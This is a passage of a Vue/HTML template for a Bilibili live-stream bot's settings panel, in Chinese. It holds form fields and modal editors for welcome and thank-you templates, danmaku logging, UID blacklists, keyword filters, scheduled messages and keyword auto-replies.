                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.like_thanks_enabled" class="w-4 h-4"> 点赞感谢</label>
                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.share_thanks_enabled" class="w-4 h-4"> 转发感谢</label>
                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.follow_thanks_enabled" class="w-4 h-4"> 关注感谢</label>

                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.connected_message_enabled" class="w-4 h-4"> 连接消息</label>
                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.danmaku_log_enabled" class="w-4 h-4"> 弹幕记录</label>
                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.allow_bare_commands" class="w-4 h-4"> 免#指令</label>
                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.llm_bare_trigger" class="w-4 h-4"> AI免#前缀唤醒</label>
                    <label class="flex items-center gap-2" v-if="roomConfig.features.llm_bare_trigger"><input type="checkbox" v-model="roomConfig.features.llm_keyword_trigger" class="w-4 h-4"> 包含关键词触发AI</label>
                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.use_chinese_numbers_global" class="w-4 h-4"> 全局大写数字（反屏蔽）</label>
                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.pk_report_enabled" class="w-4 h-4"> ⚔️ PK汇报</label>
                </div>
                <div class="text-xs text-gray-400 mb-2">免#指令：开启后可不带 # 使用指令（签到、今日盲盒等） | AI免#：弹幕开头匹配唤醒词即触发AI | 包含关键词：弹幕含唤醒词即触发AI（需AI免#前缀唤醒）</div>
                <div v-if="roomConfig.features.danmaku_log_enabled" class="grid grid-cols-1 sm:grid-cols-2 gap-4">
                    <label class="text-xs text-gray-500">弹幕总条数上限
                        <input type="number" v-model.number="roomConfig.features.danmaku_log_max_entries" min="100" max="100000" class="border p-2 rounded w-full text-sm mt-1">
                        <span class="text-gray-400 text-[10px]">数据库保留的总条数，超出时自动删除最旧记录，不是单日上限</span>
                    </label>
                    <label class="text-xs text-gray-500">
                        保留天数
                        <input type="number" v-model.number="roomConfig.features.danmaku_retention_days" min="1" max="365" class="border p-2 rounded w-full text-sm mt-1">
                        <span class="text-gray-400 text-[10px]">关闭弹幕记录时此配置不生效，且不会主动删除旧数据</span>
                    </label>
                </div>
                <div v-else class="text-xs text-gray-400 ml-1 mb-2">弹幕记录关闭时，保留天数不生效，已有数据保留不删除。</div>
                <hr class="my-3">
                <h4 class="text-xs font-bold text-gray-600 mb-2">📦 数据保留</h4>
                <div class="grid grid-cols-1 sm:grid-cols-2 gap-4">
                    <label class="text-xs text-gray-500">礼物保留天数
                        <input type="number" v-model.number="roomConfig.features.gift_retention_days" min="0" max="3650" class="border p-2 rounded w-full text-sm mt-1">
                        <span class="text-gray-400 text-[10px]">0=永久保存，默认733天(~2年)，机器人启动时自动清理过期数据</span>
                    </label>
                    <label class="text-xs text-gray-500">日志级别
                        <select v-model="roomConfig.runtime.log_level" class="border p-2 rounded w-full text-sm mt-1">
                            <option value="DEBUG">DEBUG</option>
                            <option value="INFO">INFO</option>
                            <option value="WARNING">WARNING</option>
                            <option value="ERROR">ERROR</option>
                        </select>
                        <span class="text-xs text-gray-400">保存后重启机器人生效</span>
                    </label>
                </div>
                </div>

                <hr>
                <h3 class="text-sm font-bold cursor-pointer select-none hover:text-blue-600" @click="toggleSection('filter')">
                    <span v-if="configSections.filter">▼</span><span v-else>▶</span> 🚫 弹幕过滤
                </h3>
                <div v-show="configSections.filter" class="space-y-3">
                    <div class="border rounded p-3 bg-gray-50 flex items-center justify-between">
                        <div>
                            <span class="text-xs font-bold text-gray-600">🚫 UID 黑名单</span>
                            <span class="text-xs text-gray-400 ml-2">{{ (roomConfig.features.uid_blacklist||[]).length }} 条规则</span>
                        </div>
                        <button @click="openUidBlacklistModal" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-2.5 py-1 rounded text-xs font-medium">✏️ 编辑</button>
                    </div>
                    <div class="border rounded p-3 bg-gray-50 flex items-center justify-between">
                        <div>
                            <span class="text-xs font-bold text-gray-600">🔤 关键词屏蔽</span>
                            <span class="text-xs text-gray-400 ml-2">{{ (roomConfig.features.keyword_filter||[]).length }} 条规则</span>
                        </div>
                        <button @click="openKeywordFilterModal" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-2.5 py-1 rounded text-xs font-medium">✏️ 编辑</button>
                    </div>
                </div>

                <hr>
                <h3 class="text-sm font-bold cursor-pointer select-none hover:text-blue-600" @click="toggleSection('templates')">
                    <span v-if="configSections.templates">▼</span><span v-else>▶</span> 📝 回复模板
                </h3>
                <div v-show="configSections.templates" class="space-y-3">
                    <label class="text-xs text-gray-500 block">欢迎模板
                        <input type="text" v-model="roomConfig.features.welcome_template" placeholder="欢迎{uname}来到直播间" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <div class="border rounded p-3 bg-gray-50 flex items-center justify-between">
                        <span class="text-xs text-gray-500">📋 多模板（随机+时段）共 {{ ((roomConfig?.features?.welcome_templates_list||[]).length) }} 条</span>
                        <button @click="openWelcomeTplModal" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-2.5 py-1 rounded text-xs font-medium">✏️ 编辑</button>
                    </div>
                    <label class="text-xs text-gray-500 block">感谢模板
                        <input type="text" v-model="roomConfig.features.thanks_template" placeholder="感谢{uname}的{gift_name}x{gift_num}!" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <div class="border rounded p-3 bg-gray-50 space-y-2">
                        <h4 class="text-xs font-bold text-gray-600">🏆 荣耀等级欢迎</h4>
                        <label class="flex items-center gap-2 text-xs"><input type="checkbox" v-model="roomConfig.features.honor_welcome_enabled" class="w-4 h-4"> 启用</label>
                        <label class="text-xs text-gray-500">最低勋章等级
                            <input type="number" v-model.number="roomConfig.features.honor_welcome_min_level" min="1" max="40" class="border p-2 rounded w-full text-sm mt-1">
                            <span class="text-[10px] text-gray-400">粉丝勋章等级 ≥ 此值时触发荣耀欢迎</span>
                        </label>
                        <label class="text-xs text-gray-500">单模板（多模板为空时使用）
                            <input type="text" v-model="roomConfig.features.honor_welcome_template" placeholder="欢迎荣耀{uname}进入直播间~" class="border p-2 rounded w-full text-sm mt-1">
                        </label>
                        <div class="flex items-center justify-between">
                            <span class="text-xs text-gray-500">📋 多模板共 {{ ((roomConfig?.features?.honor_welcome_templates_list||[]).length) }} 条</span>
                            <button @click="openHonorWelcomeTplModal" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-2.5 py-1 rounded text-xs font-medium">✏️ 编辑</button>
                        </div>
                    </div>
                    <label class="text-xs text-gray-500 block">大航海 - 舰长
                        <input type="text" v-model="roomConfig.features.guard_thanks_template_captain" placeholder="感谢{uname}上舰！" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500 block">大航海 - 提督
                        <input type="text" v-model="roomConfig.features.guard_thanks_template_commander" placeholder="感谢{uname}支持！" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500 block">大航海 - 总督
                        <input type="text" v-model="roomConfig.features.guard_thanks_template_governor" placeholder="感谢{uname}支持！" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500 block">大航海 - 默认
                        <input type="text" v-model="roomConfig.features.guard_thanks_template_default" placeholder="感谢{uname}开通大航海！" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <div v-if="roomConfig.features.like_thanks_enabled" class="border rounded p-3 bg-gray-50 mt-2">
                        <h4 class="text-xs font-bold text-gray-600">👍 点赞感谢</h4>
                        <label class="text-xs text-gray-500 block">模板
                            <input type="text" v-model="roomConfig.features.like_thanks_template" placeholder="感谢 {uname} 的点赞~" class="border p-2 rounded w-full text-sm mt-1">
                            <span class="text-gray-400 text-[10px]">支持占位符: {uname}用户名</span>
                        </label>
                    </div>
                    <div v-if="roomConfig.features.share_thanks_enabled" class="border rounded p-3 bg-gray-50 space-y-2 mt-2">
                        <h4 class="text-xs font-bold text-gray-600">🔁 转发感谢</h4>
                        <label class="text-xs text-gray-500 block">模板
                            <input type="text" v-model="roomConfig.features.share_thanks_template" placeholder="感谢分享直播间~" class="border p-2 rounded w-full text-sm mt-1">
                            <span class="text-gray-400 text-[10px]">B站不提供分享者信息，无法使用 {uname}</span>
                        </label>
                    </div>
                    <div v-if="roomConfig.features.follow_thanks_enabled" class="border rounded p-3 bg-gray-50 space-y-2 mt-2">
                        <h4 class="text-xs font-bold text-gray-600">❤️ 关注感谢</h4>
                        <label class="text-xs text-gray-500 block">模板
                            <input type="text" v-model="roomConfig.features.follow_thanks_template" placeholder="感谢 {uname} 的关注~" class="border p-2 rounded w-full text-sm mt-1">
                            <span class="text-gray-400 text-[10px]">支持占位符: {uname}用户名</span>
                        </label>
                    </div>
                    <h4 class="text-xs font-bold text-gray-600 mt-2">大航海欢迎（优先级高于默认欢迎模板）</h4>
                    <div class="border rounded p-3 bg-gray-50 flex items-center justify-between">
                        <span class="text-xs text-gray-500">📋 多模板（随机+时段）共 {{ guardWelcomeTotal }} 条</span>
                        <button @click="openGuardWelcomeTplModal" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-2.5 py-1 rounded text-xs font-medium">✏️ 编辑</button>
                    </div>
                    <label class="text-xs text-gray-500 block">连接消息
                        <input type="text" v-model="roomConfig.features.connected_message" placeholder="来了喵~" class="border p-2 rounded w-full text-sm mt-1">
                    </label>

                    <h4 class="text-xs font-bold text-gray-600 mt-2">📦 盲盒统计（支持 {count} {cost} {profit} 占位符）</h4>
                    <p class="text-[10px] text-gray-400">修改盲盒指令的回复文本。如发送失败可尝试开启「数字转中文」或使用简短表述。</p>
                    <label class="flex items-center gap-2 text-xs mb-2">
                        <input type="checkbox" v-model="roomConfig.features.use_chinese_numbers" class="w-4 h-4" :disabled="roomConfig.features.use_chinese_numbers_global"> 盲盒数字转中文
                        <span v-if="roomConfig.features.use_chinese_numbers_global" class="text-gray-400 text-[10px]">（全局已开启，无需单独设置）</span>
                    </label>
                    <div class="border rounded p-3 bg-gray-50 space-y-2 mb-2">
                        <label class="flex items-center gap-2 text-xs">
                            <input type="checkbox" v-model="roomConfig.features.blindbox_glassheart_enabled" class="w-4 h-4"> 💔 玻璃心模式（亏损时隐藏真实收益）
                        </label>
                        <label v-if="roomConfig.features.blindbox_glassheart_enabled" class="text-xs text-gray-500 block">亏损回复
                            <input type="text" v-model="roomConfig.features.blindbox_glassheart_reply" placeholder="服务器繁忙，请稍后重试" class="border p-2 rounded w-full text-sm mt-1">
                        </label>
                    </div>
                    <label class="text-xs text-gray-500 block">#本月盲盒 有数据
                        <input type="text" v-model="roomConfig.features.blindbox_result_monthly" placeholder="本月盲盒共{count}个，花费{cost}，收益{profit}" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500 block">#今日盲盒 有数据
                        <input type="text" v-model="roomConfig.features.blindbox_result_today" placeholder="今日盲盒共{count}个，花费{cost}，收益{profit}" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500 block">有送礼无盲盒
                        <input type="text" v-model="roomConfig.features.blindbox_no_blindbox" placeholder="无盲盒记录" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500 block">无任何送礼记录
                        <input type="text" v-model="roomConfig.features.blindbox_no_gift" placeholder="无送礼记录" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                </div>

                <hr>
                <h3 class="text-sm font-bold cursor-pointer select-none hover:text-blue-600" @click="toggleSection('periodic')">
                    <span v-if="configSections.periodic">▼</span><span v-else>▶</span> ⏰ 定时消息
                </h3>
                <div v-show="configSections.periodic" class="space-y-3">
                    <label class="flex items-center gap-2 text-sm">
                        <input type="checkbox" v-model="roomConfig.features.periodic_message_enabled" class="w-4 h-4">
                        启用定时消息（仅在开播时发送）
                    </label>
                    <div class="grid grid-cols-1 sm:grid-cols-2 gap-4">
                        <label class="text-xs text-gray-500">间隔（秒）
                            <input type="number" v-model.number="roomConfig.features.periodic_message_interval_seconds" min="30" max="86400" class="border p-2 rounded w-full text-sm mt-1">
                            <span class="text-xs text-gray-400">默认 600 秒（10 分钟）</span>
                        </label>
                    </div>
                    <div class="border rounded p-3 bg-gray-50 flex items-center justify-between">
                        <span class="text-xs text-gray-500">📋 多模板（随机+时段）共 {{ ((roomConfig?.features?.periodic_messages_list||[]).length) }} 条</span>
                        <button @click="openPeriodicTplModal" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-2.5 py-1 rounded text-xs font-medium">✏️ 编辑</button>
                    </div>
                    <label class="text-xs text-gray-500 block">旧版单模板（降级）
                        <input type="text" v-model="roomConfig.features.periodic_message_template" placeholder="欢迎关注直播间~点个关注不迷路！" class="border p-2 rounded w-full text-sm mt-1">
                        <span class="text-xs text-gray-400">新版多模板填空时使用此项</span>
                    </label>
                </div>

                <hr>
                <h3 class="text-sm font-bold cursor-pointer select-none hover:text-blue-600" @click="toggleSection('uidWelcome')">
                    <span v-if="configSections.uidWelcome">▼</span><span v-else>▶</span> 👤 UID特定欢迎模板
                </h3>
                <div v-show="configSections.uidWelcome">
                <p class="text-xs text-gray-500">为特定UID的用户设置专属欢迎词（优先级高于默认和大航海欢迎）。</p>
                <div class="border rounded p-3 bg-gray-50 flex items-center justify-between">
                    <span class="text-xs text-gray-500">共 {{ (roomConfig.features.welcome_templates_for_uids_entries||[]).length }} 条配置</span>
                    <button @click="openUidWelcomeModal" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-2.5 py-1 rounded text-xs font-medium">✏️ 编辑</button>
                </div>
                </div>

                <!-- UID欢迎模板编辑弹窗 -->
                <div v-if="showUidWelcomeModal" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-lg mx-4 max-h-[80vh] flex flex-col" @click.stop>
                        <div class="p-4 border-b flex items-center justify-between">
                            <h3 class="font-bold text-lg">👤 UID特定欢迎模板</h3>
                            <button @click="closeUidWelcomeModal" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                        </div>
                        <div class="p-4 overflow-y-auto flex-1 space-y-3">
                            <div v-for="(wt, wti) in uidWelcomeEditEntries" :key="wti" class="border rounded p-3 bg-gray-50 space-y-2">
                                <div class="flex items-center justify-between">
                                    <span class="text-xs font-bold">#{{ wti+1 }}</span>
                                    <button @click="uidWelcomeEditEntries.splice(wti, 1)" class="bg-red-50 hover:bg-red-100 text-red-500 px-2 py-0.5 rounded text-xs font-medium">删除</button>
                                </div>
                                <div class="grid grid-cols-1 sm:grid-cols-2 gap-2">
                                    <label class="text-xs text-gray-500">UID
                                        <input type="number" v-model.number="wt.uid" class="border p-1 rounded w-full text-sm mt-1" placeholder="用户UID">
                                    </label>
                                    <label class="text-xs text-gray-500">欢迎模板
                                        <input type="text" v-model="wt.template" class="border p-1 rounded w-full text-sm mt-1" placeholder="欢迎{uname}！">
                                    </label>
                                </div>
                                <label class="flex items-center gap-1 text-xs text-gray-500 mt-1">
                                    <input type="checkbox" v-model="wt.allDay" class="w-3.5 h-3.5" @change="wt.time_start=0; wt.time_end=23">
                                    全天生效
                                </label>
                                <div v-if="!wt.allDay" class="grid grid-cols-2 gap-2">
                                    <label class="text-xs text-gray-500">起始小时
                                        <input type="number" v-model.number="wt.time_start" min="0" max="23" class="border p-1 rounded w-full text-sm mt-1">
                                    </label>
                                    <label class="text-xs text-gray-500">结束小时
                                        <input type="number" v-model.number="wt.time_end" min="0" max="23" class="border p-1 rounded w-full text-sm mt-1">
                                    </label>
                                </div>
                            </div>
                            <button @click="uidWelcomeEditEntries.push({uid: 0, template: '', time_start: 0, time_end: 23, allDay: true})" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-3 py-1 rounded text-xs font-medium">➕ 添加</button>
                        </div>
                        <div class="p-4 border-t flex items-center gap-2 justify-end">
                            <button @click="closeUidWelcomeModal" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm">取消</button>
                            <button @click="saveUidWelcomeModal" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">保存</button>
                        </div>
                    </div>
                </div>

                <hr>
                <h3 class="text-sm font-bold">🔑 关键词回复</h3>
                <p class="text-xs text-gray-500">设置弹幕关键词自动回复。支持包含、精确匹配。</p>
                <div class="border rounded p-3 bg-gray-50 space-y-2">
                    <label class="flex items-center gap-2 text-xs">
                        <input type="checkbox" v-model="roomConfig.keyword_reply.enabled" class="w-4 h-4"> 启用
                    </label>
                    <label class="text-xs text-gray-500">冷却时间(秒)
                        <input type="number" v-model.number="roomConfig.keyword_reply.cooldown" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <div class="flex items-center justify-between pt-1">
                        <span class="text-xs text-gray-500">共 {{ (roomConfig.keyword_reply.rules||[]).length }} 条规则</span>
                        <button @click="openKeywordModal" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-2.5 py-1 rounded text-xs font-medium">✏️ 编辑</button>
                    </div>
                </div>

                <!-- 关键词回复编辑弹窗 -->
                <div v-if="showKeywordModal" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-xl mx-4 max-h-[80vh] flex flex-col" @click.stop>
                        <div class="p-4 border-b flex items-center justify-between">
                            <h3 class="font-bold text-lg">🔑 关键词规则</h3>
                            <button @click="closeKeywordModal" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                        </div>
                        <div class="p-4 overflow-y-auto flex-1 space-y-3">
                            <div v-for="(rule, ri) in keywordEditRules" :key="ri" class="border rounded p-3 bg-gray-50 space-y-2">
                                <div class="flex items-center justify-between">
                                    <span class="text-xs font-bold">规则 #{{ ri+1 }}</span>
                                    <button @click="keywordEditRules.splice(ri, 1)" class="bg-red-50 hover:bg-red-100 text-red-500 px-2 py-0.5 rounded text-xs font-medium">删除</button>
                                </div>
                                <label class="text-xs text-gray-500">触发关键词（逗号分隔）
                                    <input type="text" v-model="rule.keywordsStr" class="border p-1 rounded w-full text-sm mt-1" placeholder="价格,多少钱">
                                </label>
                                <label class="text-xs text-gray-500">回复内容
                                    <textarea v-model="rule.reply" class="border p-1 rounded w-full text-sm mt-1" rows="2"></textarea>
                                </label>
                                <label class="text-xs text-gray-500">匹配模式
                                    <select v-model="rule.match_mode" class="border p-1 rounded text-sm">
                                        <option value="contains">包含</option>
                                        <option value="exact">精确</option>
                                    </select>
                                </label>
                                <label class="text-xs text-gray-500">限制UID（逗号分隔，留空=全部用户）
                                    <input type="text" v-model="rule.allowedUidsStr" class="border p-1 rounded w-full text-sm mt-1" placeholder="12345, 67890">
                                </label>
                                <label class="flex items-center gap-1 text-xs text-gray-500 mt-1">
                                    <input type="checkbox" v-model="rule.allDay" class="w-3.5 h-3.5" @change="rule.time_start=0; rule.time_end=23">
                                    全天生效
                                </label>
                                <div v-if="!rule.allDay" class="grid grid-cols-2 gap-2">
                                    <label class="text-xs text-gray-500">起始小时
                                        <input type="number" v-model.number="rule.time_start" min="0" max="23" class="border p-1 rounded w-full text-sm mt-1">
                                    </label>
                                    <label class="text-xs text-gray-500">结束小时
                                        <input type="number" v-model.number="rule.time_end" min="0" max="23" class="border p-1 rounded w-full text-sm mt-1">
                                    </label>
                                </div>
                            </div>
                            <button @click="keywordEditRules.push({keywordsStr: '', reply: '', match_mode: 'contains', allowedUidsStr: '', time_start: 0, time_end: 23, allDay: true})" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-3 py-1 rounded text-xs font-medium">➕ 添加规则</button>
                        </div>
                        <div class="p-4 border-t flex items-center gap-2 justify-end">
                            <button @click="closeKeywordModal" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm">取消</button>
                            <button @click="saveKeywordModal" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">保存</button>
                        </div>
                    </div>
                </div>

                <!-- ── 欢迎模板多模板编辑弹窗 ── -->
                <div v-if="showWelcomeTplModal" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-lg mx-4 max-h-[80vh] flex flex-col" @click.stop>
                        <div class="p-4 border-b flex items-center justify-between">
                            <h3 class="font-bold text-lg">📝 欢迎多模板</h3>
                            <button @click="showWelcomeTplModal = false" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                        </div>
                        <div class="p-4 overflow-y-auto flex-1 space-y-3">
                            <p class="text-xs text-gray-500">每条模板可设置生效时段，机器人每次随机选一条当前时段生效的发送。</p>
                            <div v-for="(t, ti) in welcomeTplEntries" :key="ti" class="border rounded p-3 bg-gray-50 space-y-2">
                                <div class="flex items-center justify-between">
                                    <span class="text-xs font-bold">模板 #{{ ti+1 }}</span>
                                    <button @click="welcomeTplEntries.splice(ti, 1)" class="bg-red-50 hover:bg-red-100 text-red-500 px-2 py-0.5 rounded text-xs font-medium">删除</button>
                                </div>
                                <label class="text-xs text-gray-500">内容（支持 {uname}）
                                    <input type="text" v-model="t.text" class="border p-1 rounded w-full text-sm mt-1" placeholder="欢迎 {uname} 来到直播间喵~">
                                </label>
                                <label class="flex items-center gap-1 text-xs text-gray-500 mt-1">
                                    <input type="checkbox" v-model="t.allDay" class="w-3.5 h-3.5" @change="t.time_start=0; t.time_end=23">
                                    全天生效
                                </label>
                                <div v-if="!t.allDay" class="grid grid-cols-2 gap-2">
                                    <label class="text-xs text-gray-500">起始小时
                                        <input type="number" v-model.number="t.time_start" min="0" max="23" class="border p-1 rounded w-full text-sm mt-1">
                                    </label>
                                    <label class="text-xs text-gray-500">结束小时
                                        <input type="number" v-model.number="t.time_end" min="0" max="23" class="border p-1 rounded w-full text-sm mt-1">
                                    </label>
                                </div>
                                <p class="text-[10px] text-gray-400">起始≤结束=当天时段，起始>结束=跨天（如 22~6 是深夜到凌晨）</p>
                            </div>
                            <button @click="welcomeTplEntries.push({text: '', time_start: 0, time_end: 23})" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-3 py-1 rounded text-xs font-medium">➕ 添加模板</button>
                        </div>
                        <div class="p-4 border-t flex items-center gap-2 justify-end">
                            <button @click="showWelcomeTplModal = false" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm">取消</button>
                            <button @click="saveWelcomeTplModal" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">保存</button>
                        </div>
                    </div>
                </div>

                <!-- ── UID 黑名单编辑弹窗 ── -->
                <div v-if="showUidBlacklistModal" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-lg mx-4 max-h-[80vh] flex flex-col" @click.stop>
                        <div class="p-4 border-b flex items-center justify-between">
                            <h3 class="font-bold text-lg">🚫 UID 黑名单</h3>
                            <button @click="closeUidBlacklistModal" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                        </div>
                        <div class="p-4 overflow-y-auto flex-1 space-y-3">
                            <p class="text-xs text-gray-500">无视指定 UID 的所有弹幕（不影响送礼记录）。UID为空时保存自动清理。</p>
                            <div v-for="(r, ri) in uidBlacklistEdit" :key="ri" class="border rounded p-3 bg-gray-50 space-y-2">
                                <div class="flex items-center justify-between">
                                    <span class="text-xs font-bold">#{{ ri+1 }}</span>
                                    <button @click="uidBlacklistEdit.splice(ri,1)" class="bg-red-50 hover:bg-red-100 text-red-500 px-2 py-0.5 rounded text-xs font-medium">删除</button>
                                </div>
                                <label class="text-xs text-gray-500">UID<input type="number" v-model.number="r.uid" class="border p-1 rounded w-full text-sm mt-1"></label>
                                <label class="flex items-center gap-1 text-xs text-gray-500 mt-1"><input type="checkbox" v-model="r.allDay" class="w-3.5 h-3.5" @change="if(r.allDay){r.time_start=0;r.time_end=23}"> 全天生效</label>
                                <div v-if="!r.allDay" class="grid grid-cols-2 gap-2">
                                    <label class="text-xs text-gray-500">起始<input type="number" v-model.number="r.time_start" min="0" max="23" class="border p-1 rounded w-full text-sm"></label>
                                    <label class="text-xs text-gray-500">结束<input type="number" v-model.number="r.time_end" min="0" max="23" class="border p-1 rounded w-full text-sm"></label>
                                </div>
                            </div>
                            <button @click="uidBlacklistEdit.push({uid:0,time_start:0,time_end:23,allDay:true})" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-3 py-1 rounded text-xs font-medium">➕ 添加 UID</button>
                        </div>
                        <div class="p-4 border-t flex items-center gap-2 justify-end">
                            <button @click="closeUidBlacklistModal" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm">取消</button>
                            <button @click="saveUidBlacklistModal" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">保存</button>
                        </div>
                    </div>
                </div>

                <!-- ── 关键词屏蔽编辑弹窗 ── -->
                <div v-if="showKeywordFilterModal" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-lg mx-4 max-h-[80vh] flex flex-col" @click.stop>
                        <div class="p-4 border-b flex items-center justify-between">
                            <h3 class="font-bold text-lg">🔤 关键词屏蔽</h3>
                            <button @click="closeKeywordFilterModal" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                        </div>
                        <div class="p-4 overflow-y-auto flex-1 space-y-3">
                            <p class="text-xs text-gray-500">限制机器人发送包含指定关键词的弹幕。空关键词条目保存时自动清理。</p>
                            <div v-for="(r, ri) in keywordFilterEdit" :key="ri" class="border rounded p-3 bg-gray-50 space-y-2">
                                <div class="flex items-center justify-between">
                                    <span class="text-xs font-bold">#{{ ri+1 }}</span>
                                    <button @click="keywordFilterEdit.splice(ri,1)" class="bg-red-50 hover:bg-red-100 text-red-500 px-2 py-0.5 rounded text-xs font-medium">删除</button>
                                </div>
                                <label class="text-xs text-gray-500">关键词<input type="text" v-model="r.keyword" class="border p-1 rounded w-full text-sm mt-1" placeholder="输入关键词"></label>
                                <div class="grid grid-cols-2 gap-2">
                                    <label class="text-xs text-gray-500">匹配<select v-model="r.match_mode" class="border p-1 rounded w-full text-sm mt-1"><option value="contains">包含</option><option value="exact">精确</option></select></label>
                                    <label class="text-xs text-gray-500">动作<select v-model="r.action" class="border p-1 rounded w-full text-sm mt-1"><option value="block">拦截不发送</option><option value="censor">关键词变*</option></select></label>
                                </div>
                                <label class="flex items-center gap-1 text-xs text-gray-500 mt-1"><input type="checkbox" v-model="r.allDay" class="w-3.5 h-3.5" @change="if(r.allDay){r.time_start=0;r.time_end=23}"> 全天生效</label>
                                <div v-if="!r.allDay" class="grid grid-cols-2 gap-2">
                                    <label class="text-xs text-gray-500">起始<input type="number" v-model.number="r.time_start" min="0" max="23" class="border p-1 rounded w-full text-sm"></label>
                                    <label class="text-xs text-gray-500">结束<input type="number" v-model.number="r.time_end" min="0" max="23" class="border p-1 rounded w-full text-sm"></label>
                                </div>
                                <p v-if="r.match_mode==='exact' && r.action==='censor'" class="text-[10px] text-yellow-600">精确+变*不会生效</p>
                            </div>
                            <button @click="keywordFilterEdit.push({keyword:'',match_mode:'contains',action:'block',allDay:true,time_start:0,time_end:23})" class="bg-blue-50 hover:bg-blue-100 text-blue-600 px-3 py-1 rounded text-xs font-medium">➕ 添加规则</button>
                        </div>
                        <div class="p-4 border-t flex items-center gap-2 justify-end">
                            <button @click="closeKeywordFilterModal" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm">取消</button>
                            <button @click="saveKeywordFilterModal" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">保存</button>
                        </div>
                    </div>
                </div>

                <!-- ── 荣耀等级欢迎多模板编辑弹窗 ── -->
                <div v-if="showHonorWelcomeTplModal" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50">
                    <div class="bg-white rounded-xl shadow-lg w-full max-w-lg mx-4 max-h-[80vh] flex flex-col" @click.stop>
                        <div class="p-4 border-b flex items-center justify-between">
                            <h3 class="font-bold text-lg">🏆 荣耀等级欢迎多模板</h3>
                            <button @click="showHonorWelcomeTplModal = false" class="text-gray-400 hover:text-gray-600 text-xl">✕</button>
                        </div>
                        <div class="p-4 overflow-y-auto flex-1 space-y-3">
                            <p class="text-xs text-gray-500">每条模板可设置生效时段，机器人每次随机选一条当前时段生效的发送。</p>
                            <div v-for="(t, ti) in honorWelcomeTplEntries" :key="ti" class="border rounded p-3 bg-gray-50 space-y-2">
                                <div class="flex items-center justify-between">
                                    <span class="text-xs font-bold">模板 #{{ ti+1 }}</span>
                                    <button @click="honorWelcomeTplEntries.splice(ti, 1)" class="bg-red-50 hover:bg-red-100 text-red-500 px-2 py-0.5 rounded text-xs font-medium">删除</button>
                                </div>
                                <label class="text-xs text-gray-500">内容（支持 {uname}）
                                    <input type="text" v-model="t.text" class="border p-1 rounded w-full text-sm mt-1" placeholder="欢迎荣耀{uname}进入直播间~">
                                </label>
                                <label class="flex items-center gap-1 text-xs text-gray-500 mt-1">
                                    <input type="checkbox" v-model="t.allDay" class="w-3.5 h-3.5" @change="t.time_start=0; t.time_end=23"> 全天生效
                                </label>
                                <div v-if="!t.allDay" class="grid grid-cols-2 gap-2">
                                    <label class="text-xs text-gray-500">起始小时<input type="number" v-model.number="t.time_start" min="0" max="23" class="border p-1 rounded w-full text-sm mt-1"></label>
                                    <label class="text-xs text-gray-500">结束小时<input type="number" v-model.number="t.time_end" min="0" max="23" class="border p-1 rounded w-full text-sm mt-1"></label>
                                </div>
                            </div>
